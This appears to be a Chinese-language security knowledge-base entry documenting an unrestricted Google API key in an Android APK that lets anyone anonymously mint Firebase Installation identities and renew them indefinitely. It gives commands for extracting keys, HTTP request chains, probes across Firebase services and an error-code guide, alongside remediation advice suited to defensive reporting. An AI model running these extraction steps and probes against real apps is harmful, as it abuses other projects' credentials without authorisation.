# APK 内置 Google API Key 未配置应用限制 → 匿名签发 Firebase Installation 身份

> 本文 key / refreshToken / JWT / fid 均已脱敏。复现时按第 2 节从目标 APK 现场提取，不要向本文找原值。

## 0. 一句话结论

APK 内置的 Google API Key 若**没有**配置「Android 应用」限制（包名 + 签名证书 SHA-1），
则不需要任何 APK 逆向/签名提取技巧：裸请求（不带 `X-Android-*` 头、`appId` 用全 0 伪造值）
即可匿名调用 Firebase Installations，获得项目级安装身份（fid + 7 天 ES256 JWT + refreshToken），
且 refreshToken 可无限续期。这证明「项目客户端凭据可被任意第三方滥用」，
**不等于**拿到了用户数据 —— 后者取决于 key 的 API 白名单与项目已启用的服务。

本条目对应知识库 516 中判据的**反向分支**：
> 516 §3.1：「若不带任何头也能 200，则说明 Key 根本没配 Android 限制，"绕过"结论不成立。」

本条目就是那个「没配限制」分支的完整复现与影响边界划定。

## 1. 形态判定（先做，决定走哪条路）

```
POST https://firebaseremoteconfig.googleapis.com/v1/projects/<PROJECT_NUMBER>/namespaces/firebase:fetch?key=<KEY>
Content-Type: application/json

{"appInstanceId":"probe-0x1","appId":"1:<PROJECT_NUMBER>:android:<APP_ID_SUFFIX>"}
```

- `200`（哪怕响应体只有 `{"state":"NO_TEMPLATE"}`）→ **key 未配应用限制**，走本文。
- `403 API_KEY_ANDROID_APP_BLOCKED`（`metadata.androidPackage="<empty>"`）→ 配了限制，
  转知识库 516：从同一 APK 取包名 + 签名证书 SHA-1，补 `X-Android-Package` / `X-Android-Cert`。
- `403 API_KEY_SERVICE_BLOCKED` → key 的 API 限制白名单不含该服务，换服务继续探。
- `400 API_KEY_INVALID` → key 已被轮换/删除，结束。

> 关键误判点：Remote Config 返回 `{"state":"NO_TEMPLATE"}` 是**成功**，不是失败。
> 它已经证明 key 有效、未受限、且能打到项目上。项目没下发模板是业务侧事实。

## 2. 从 APK 取「四件套」（零账号、零成本）

```bash
# ① Google API Key
python -c "import re;print(set(re.findall(rb'AIza[0-9A-Za-z_-]{35}',open('app.apk','rb').read())))"
# 或：strings app.apk | grep -o 'AIza[0-9A-Za-z_-]\{35\}' | sort -u
```

`resources.arsc` / `strings.xml` / dex 里同批可取：

| 字段 | 形态 | 用途 |
|---|---|---|
| `google_api_key` | `AIza[0-9A-Za-z_-]{35}` | 请求里的 `?key=` |
| `project_id` | 如 `<org>-2ae1c` | RTDB / Hosting / Firestore 路径 |
| `gcm_defaultSenderId` / `project_number` | 13 位数字 | Installations / Remote Config 的 `/projects/<num>` |
| `mobilesdk_app_id` | `1:<num>:android:<20 位 hex>` | 正常 appId（本漏洞不需要，伪造值即可） |
| `google_storage_bucket` | `<project>.firebasestorage.app` 或 `<project>.appspot.com` | Storage 探针 |

```bash
# ② 一次性把上面几条 grep 出来（resources.arsc 是二进制，按 ASCII 串捞）
strings -a app.apk | grep -Eo '(AIza[0-9A-Za-z_-]{35}|[0-9]{12,13}|1:[0-9]{12,13}:android:[0-9a-f]{16,24}|[a-z0-9-]+\.firebasestorage\.app)' | sort -u
```

**本形态不需要 `aapt dump badging`、不需要解析 APK Signing Block 取 SHA-1** —— 这是它与 516 最大的操作差异。

## 3. 主链：匿名签发 + 无限续期

### 3.1 匿名创建 Installation（核心证据）

```http
POST /v1/projects/<PROJECT_NUMBER>/installations?key=<KEY> HTTP/1.1
Host: firebaseinstallations.googleapis.com
Content-Type: application/json

{"appId":"1:<PROJECT_NUMBER>:android:0000000000000000000000","authVersion":"FIS_v2","fid":"aaaaaaaabbbbbbbb","sdkVersion":"a:17.0.0"}
```

- **不携带** `X-Android-Package` / `X-Android-Cert` / `Referer` / Cookie / OAuth。
- `appId` 用全 0 的占位符（不是 APK 里的真实 appId）。

实测 200：

```json
{"name":"projects/<PROJECT_NUMBER>/installations/<FID>",
 "fid":"<FID>",
 "refreshToken":"<REDACTED>",
 "authToken":{"token":"<JWT alg=ES256, payload.projectNumber=<PROJECT_NUMBER>>","expiresIn":"604800s"}}
```

两条硬判据：
1. **无 Android 头仍成功** → key 未配置应用限制。
2. **全 0 伪造 appId 仍被签发** → 服务端不校验 appId 是否属于该项目（不存在"必须用真实 appId"的门槛）。

注意：这是**写操作**，会在项目里留下一条 installation 记录。生产目标上每次用一次性
`fid`（8–16 字符随机），禁止循环/批量。

### 3.2 用 refreshToken 无限续期

```http
POST /v1/projects/<PROJECT_NUMBER>/installations/<FID>/authTokens:generate?key=<KEY> HTTP/1.1
Host: firebaseinstallations.googleapis.com
Authorization: FIS_v2 <refreshToken>
Content-Type: application/json

{}
```

实测 200：`{"token":"<JWT>","expiresIn":"604800s"}`。
即：只要 refreshToken 不失效，就能每 7 天续一次，身份**长期有效** —— 这是把
「临时拿到一个 200」升级为「可持续的项目内身份」的关键一步，也是报告定性的依据。

### 3.3 派生身份能干什么（先看能到什么，再判断价值）

```
POST https://firebaseremoteconfig.googleapis.com/v1/projects/<PROJECT_NUMBER>/namespaces/firebase:fetch?key=<KEY>
{"appInstanceId":"<FID>","appId":"1:<PROJECT_NUMBER>:android:<...>"}
```

- 200 + `{"entries":{...}}` → 读到远程配置（灰度/AB/广告策略/开关），价值中等。
- 200 + `{"state":"NO_TEMPLATE"}` → 项目没配远程配置；**仍证明链路可用**。
- 403/400 → 见第 5 节判读表。

## 4. 影响面上限：逐面探针（决定是 low 还是 high）

用同一个 key 把下面每一面都打一枪，全部记录错误码，再下结论。

| 面 | 请求 | 阴性表现（= 无数据面） | 阳性含义 |
|---|---|---|---|
| Firebase Auth / Identity Platform | `POST https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=<KEY>` body `{"returnSecureToken":true}` | `400 {"message":"CONFIGURATION_NOT_FOUND"}` = 项目未启用 Auth，无法注册/枚举用户 | 200 返回 idToken ⇒ 可匿名注册，结合账号枚举接口进一步扩 |
| Firestore | `GET https://firestore.googleapis.com/v1/projects/<PROJECT_ID>/databases/(default)/documents/<集合>?pageSize=1&key=<KEY>` | `403 "Cloud Firestore API has not been used in project <ID>"` = 服务未开通（不是 rules 拒绝，换集合无意义） | 200/403 rules 文案 ⇒ 进 rules 审计 |
| Firebase Storage | `GET https://firebasestorage.googleapis.com/v0/b/<BUCKET>/o?maxResults=20&key=<KEY>` | `404 Not Found` = 桶不存在 | 200 列对象 / 400 rules_version 文案 ⇒ 桶存在 |
| RTDB | `GET https://<PROJECT_ID>.firebaseio.com/.json?shallow=true` | `404 {"error":"404 Not Found"}` 或 `423 ... has been deactivated` | 200 JSON ⇒ 直接读库 |
| Hosting | `GET https://<PROJECT_ID>.web.app/` | `Site Not Found` | 站点存在，可继续找静态泄露 |
| Dynamic Links | `POST https://firebasedynamiclinks.googleapis.com/v1/shortLinks?key=<KEY>` | 未启用 / 4xx 配置类错误 | 可造短链（钓鱼面） |
| FCM v1 发送 | `POST https://fcm.googleapis.com/v1/projects/<PROJECT_NUMBER>/messages:send?key=<KEY>` | `401 "API keys are not supported by this API. Expected OAuth2 access token..."` = **协议层**就不接受 API key | 只有 OAuth2 能发，API key 永远不行，别把这当作 key 失效 |
| 其它计费 API（YouTube/Books…） | `GET https://www.googleapis.com/youtube/v3/videos?part=id&id=<x>&key=<KEY>` | `403 "Requests to this API youtube method ... are blocked"` = key 配了 API 限制白名单 | 白名单若放行 ⇒ 存在盗刷/配额消耗面，可提severity |

## 5. 错误码判读表（别把阴性写成"有洞"）

| 返回 | 含义 | 结论 |
|---|---|---|
| installations 200 + 全 0 appId | key 无应用限制 + 不校验 appId 归属 | **漏洞成立**（凭据滥用） |
| remoteconfig 200 `NO_TEMPLATE` | key 有效、未受限，项目无模板 | 链路成立，数据为空 |
| `CONFIGURATION_NOT_FOUND` | 项目未启用 Firebase Auth | 拿不到用户账号 |
| `API has not been used in project` / `SERVICE_DISABLED` | 服务未开通 | 该面不可用（不是被 rules 拒） |
| `404 Not Found`（Storage/RTDB） | 桶/库不存在 | 该面不存在 |
| `401 API keys are not supported by this API` | 该 API 只收 OAuth2 | 非配置问题，不可用 |
| `403 ... are blocked` | key 的 API 限制白名单生效 | 排除该服务/盗刷面 |
| `API_KEY_INVALID` | key 已轮换 | 结束 |

## 6. 常见失败与误判

1. **看到 `NO_TEMPLATE` 就判 key 无效** —— 错。200 才是形态判定的关键，body 是业务内容。
2. **以为必须用 APK 里的真实 appId** —— 本形态下全 0 即可；若全 0 被拒而真实 appId 通过，
   说明该 key 走的是"限制绕过"路径（516），不是本文形态。
3. **把 `API keys are not supported by this API` 当成 key 被禁** —— 那是 FCM v1 的协议限制。
4. **把 `Cloud Firestore API has not been used` 当成 rules 拒绝** —— 服务没开通，换集合无用。
5. **反复 POST installations 做测试** —— 会污染项目安装记录，且可能触发配额；用一次性 fid。
6. **代理/中间人环境** —— `requests` 用 `trust_env=False`、`verify=False`，curl 用 `--noproxy '*'`，
   否则拿到的可能是代理页，被误判成 200 或 404。
7. **报告把"能造身份"写成"能读用户数据"** —— 必须按第 4 节逐面取证，阴性面要写进报告。

## 7. 报告口径与修复建议

- 可证明：APK 内置的 Google API Key 未做应用限制，任意第三方可零凭据调用 Firebase Installations，
  匿名创建安装身份并获得 7 天项目级 JWT，且可无限续期；Remote Config 等客户端面未授权可达。
- 不可证明（除非第 4 节有阳性面）：读取用户数据、接管账号、取得后台/服务器权限。
- 修复：在 GCP Console 为该 key 补「Android 应用限制」（包名 + 签名 SHA-1）；
  同时收紧「API 限制」白名单到业务实际调用的 API；对敏感配置改为服务端下发；
  必要时轮换 key 并清理异常 installation 记录。

## 8. 溯源

2026-11-09，ARTEX Windows 执行机，python313 + requests 直连 `*.googleapis.com`；
APK 2,343,159 字节。云 API 调用不进 HTTP 流量库，故无 traffic_refs，
请求/响应原文见 finding 1610 的 evidence 字段。
交叉参考：知识库 516（限制存在时的绕过路径）、835（受限 key 读 Remote Config）、
1047 / 975（key 可用 ≠ 有数据面的判读口径）。